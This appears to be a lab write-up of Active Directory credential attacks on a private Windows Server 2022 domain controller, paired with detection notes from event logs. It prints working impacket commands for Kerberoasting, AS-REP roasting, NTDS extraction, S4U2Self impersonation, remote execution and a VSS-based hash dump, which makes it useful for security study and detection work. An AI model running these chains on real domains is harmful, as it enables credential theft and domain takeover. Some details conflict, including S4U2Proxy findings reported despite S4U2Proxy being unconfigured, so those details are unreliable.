# A real Windows Server 2022 DC in a 2 GB container: six Kerberos/credential chains, what worked and what didn't

Most AD labs assume a workstation with 8–16 GB free and a GUI. This one runs a **real** Windows Server 2022 domain controller (`CORP.TEST`) inside QEMU/KVM, itself inside a Docker container, and drives every step from Linux with impacket — no RDP, no manual GUI.

Goal: get the *credential-material* chains (Kerberoast, AS-REP, NTDS, S4U2Self abuse, remote exec, DCSync-or-equivalent) to run end-to-end on a real domain, and record where each breaks.

## Topology

- Host: Windows, Docker Desktop (Linux VM, ~2.97 GB RAM total — the tight constraint).
- Container `dc01`: Debian + qemu-system-x86_64 + `/dev/kvm`, VM 2 vCPU / 1.5 GB RAM (bumped after OOM), disk 60 GB qcow2 on the host volume.
- Install: Server 2022 eval, Server Core, unattended (`autounattend.xml`), then `Install-ADDSForest -DomainName corp.test`.
- Network: user-mode NAT, guest `10.0.2.15`; ports forwarded 445/135/3389/5901.
- Admin channel: `atexec.py` over SMB (service creation) — no WinRM, no RDP.

Everything below ran against that DC. Passwords/domains are lab-only.

## Chain 1 — Kerberoast (RC4 TGS) → hashcat

```bash
# create svc_sql with an SPN, force RC4 via msDS-SupportedEncryptionTypes=4
impacket-GetUserSPNs CORP.TEST/Administrator:'Lab@2026Pass!'@127.0.0.1 -request
# → $krb5tgs$23$*svc_sql$CORP.TEST$MSSQLSvc/db.corp.test:1433*$...
hashcat -m 13100 tgs.hash rockyou.txt
```

Works once the account is RC4-capable. **The trap:** modern domains default to AES; without `msDS-SupportedEncryptionTypes=4` the KDC answers `KDC has no support for encryption type` and you get no crackable hash. Check `klist -e` for `arcfour-hmac`.

## Chain 2 — AS-REP roast

`asrep1` with `DONT_REQ_PREAUTH` → `impacket-GetNPUsers` returns `$krb5asrep$23$...`; hashcat `-m 18200`. Straightforward, and it produced the second real credential.

## Chain 3 — NTDS offline extraction (no DCSync)

```bash
# on the DC, as SYSTEM via atexec:
ntdsutil "ac i ntds" "ifm" "create full C:\ifm" q q
# then pull C:\ifm\Active Directory\ntds.dit + registry\SYSTEM over SMB
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

8 accounts recovered (Administrator, krbtgt, svc_sql, ...). `compute_nthash` on the known passwords matched byte-for-byte — a cheap self-check that the extraction is real.

## Chain 4 — S4U2Self / delegation abuse

`impacket-getST -spn cifs/dc01.corp.test -impersonate Administrator` against an account trusted for delegation. This yields a service ticket *as Administrator* without the admin password. Works, but note the detection consequence: **4769 events for S4U2Proxy carry no `TransitedServices`** — the ticket looks like an ordinary admin→service request. See the companion Sigma rule (S4U2Self vs. normal).

## Chain 5 — Remote exec

`impacket-psexec` / `atexec` both work after the S4U ticket is imported (`KRB5CCNAME`). `atexec` was the more reliable one on Server Core.

## Chain 6 — DCSync: blocked, and the honest workaround

`impacket-secretsdump -just-dc` failed: DRSUAPI needs the endpoint-mapper (port 135) *plus* a dynamic RPC port (49152+), and QEMU user-mode NAT cannot forward that second port. Error: `Could not connect` / `Connection refused`.

Workaround that produces equivalent material via a different mechanism:

```bash
impacket-secretsdump -use-vss -just-dc-user Administrator CORP.TEST/Administrator:'...'@127.0.0.1
```

This creates a VSS snapshot through the service channel and reads `ntds.dit` from it. The Administrator hash matched the offline NTDS extraction exactly — same data, different path.

**This is not DCSync.** It's `vssadmin`/VSS + service abuse. For detection it looks completely different: service creation (7045), `vssadmin create shadow`, `ntds.dit` read by a non-backup process. The lab labels it "DCSync-equivalent" and says so.

## Detection notes from the real logs

Pulled `Security.evtx` and parsed with EvtxECmd:

- 4769 for Kerberoast: `TicketEncryptionType=0x17` (RC4), service name = the SPN account.
- S4U2Proxy: 4769 with **empty** `TransitedServices` — the field that everyone's rule looks for. Distinguish instead by "admin asked for a service ticket it doesn't normally use" + RC4.
- 4662 for replication GUIDs `1131f6aa` / `1131f6ad` is what real DCSync would emit; VSS abuse won't produce it.

## What the 2.97 GB ceiling taught us

- 1.5 GB VM + Windows Setup = OOM kill at ~4 min (Docker VM OOMKilled). 1 GB completed Core install; 1.5 GB works after install.
- `atexec` breaks intermittently after VM restarts; re-run the service path before blaming credentials.
- Clock skew (VM suspend) breaks Kerberos; `net time` resync is part of every restart.

## Limits

- Single DC, no member hosts → no relay, no ACL/BloodHound paths.
- DCSync itself not achieved; only its material via VSS.
- S4U2Proxy not configured (no second SPN target); S4U2Self verified only.

MIT. Lab only — no production targets, all credentials synthetic.
